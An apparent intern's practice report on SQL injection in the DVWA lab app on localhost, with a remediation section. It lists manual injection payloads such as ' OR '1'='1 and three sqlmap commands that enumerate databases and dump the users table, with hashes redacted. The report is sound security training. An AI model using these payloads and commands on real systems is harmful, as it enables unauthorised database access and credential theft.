# SQL Injection Report (Detection & Exploitation)

**Project:** OWASP Top 10 Audit (Practice Project, Week 1 Day 5)
**Intern:** Aryan Singh Thapa
**Target Lab:** DVWA (`http://127.0.0.1:42001/vulnerabilities/sqli/`, Kali Linux VM loopback only, security level: `low`)
**Standards:** OWASP Top 10:2025 (`A05:2025 Injection`) + WSTG v4.2 (`WSTG-INPV-05`)
**Severity:** High (`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` / draft)
**Date:** 25 Dec 2026

---

## 1. Summary

The `id` GET parameter on `/vulnerabilities/sqli/` is directly concatenated into a SQL query without parameterization or sanitization. A single quote triggers a raw database syntax error, and SQLMap successfully enumerated the `dvwa` database and extracted the `users` table.

---

## 2. Manual Testing (Single Quote Test)

| Input Payload | Observed Result                                                           |
| ------------- | ------------------------------------------------------------------------- |
| `1`           | Returned normal record (`admin`)                                          |
| `'`           | Returned 500 internal server error (confirmed injectable parameter: `id`) |
| `' OR '1'='1` | Returned all rows from the `users` table                                  |

- **Injectable Parameter:** `id` (GET query string on `/vulnerabilities/sqli/`)

---

## 3. SQLMap Exploitation Chain

_Cookie value redacted before committing to the public repository._

1. **Enumerate databases:**

   ```bash
   sqlmap -u "[http://127.0.0.1:42001/vulnerabilities/sqli/?id=1&Submit=Submit](http://127.0.0.1:42001/vulnerabilities/sqli/?id=1&Submit=Submit)" --cookie="PHPSESSID=<redacted>; security=low" --dbs --batch
   ```

   - **Databases found:** `dvwa, information_schema`

2. **Enumerate tables (`dvwa`):**

   ```bash
   sqlmap -u "[http://127.0.0.1:42001/vulnerabilities/sqli/?id=1&Submit=Submit](http://127.0.0.1:42001/vulnerabilities/sqli/?id=1&Submit=Submit)" --cookie="PHPSESSID=<redacted>; security=low" -D dvwa --tables --batch
   ```

   - **Tables found:** `users, guestbook`

3. **Extract sample table (`dvwa.users`):**

   ```bash
   sqlmap -u "[http://127.0.0.1:42001/vulnerabilities/sqli/?id=1&Submit=Submit](http://127.0.0.1:42001/vulnerabilities/sqli/?id=1&Submit=Submit)" --cookie="PHPSESSID=<redacted>; security=low" -D dvwa -T users --dump --batch
   ```

   - **Sample extracted data (redacted hashes):**
   - Database: dvwa

| user_id | user    | avatar                        | password     | last_name | first_name | last_login          | failed_login |
| ------- | ------- | ----------------------------- | ------------ | --------- | ---------- | ------------------- | ------------ |
| 1       | admin   | `/hackable/users/admin.jpg`   | `<redacted>` | admin     | admin      | 2026-12-22 07:12:41 | 0            |
| 2       | gordonb | `/hackable/users/gordonb.jpg` | `<redacted>` | Brown     | Gordon     | 2026-12-22 07:12:41 | 0            |
| 3       | 1337    | `/hackable/users/1337.jpg`    | `<redacted>` | Me        | Hack       | 2026-12-22 07:12:41 | 0            |
| 4       | pablo   | `/hackable/users/pablo.jpg`   | `<redacted>` | Picasso   | Pablo      | 2026-12-22 07:12:41 | 0            |
| 5       | smithy  | `/hackable/users/smithy.jpg`  | `<redacted>` | Smith     | Bob        | 2026-12-22 07:12:41 | 0            |

- table 'dvwa.users' dumped to CSV file '/home/kali/.local/share/sqlmap/output/127.0.0.1/dump/dvwa/users.csv'
- fetched data logged to text files under '/home/kali/.local/share/sqlmap/output/127.0.0.1'

---

## 4. Impact

An authenticated attacker can read the entire backend database (including usernames and weak MD5 password hashes), and depending on DB privileges, potentially modify data or interact with the underlying filesystem.

---

## 5. Remediation

- Use **parameterized queries / prepared statements** (PDO or `mysqli` bound parameters) so user input is never concatenated into SQL strings.
- Disable verbose SQL error messages in production (`display_errors = Off`).
- Apply least-privilege database user permissions.
- Replace weak MD5 password hashes with `Argon2id` or `bcrypt` (`password_hash()`).

---

## 6. Verification & Cleanup

- Stopped `dvwa` (`sudo dvwa-stop`) after capturing evidence.
- Redacted live `PHPSESSID` and raw password hashes prior to pushing to GitHub.
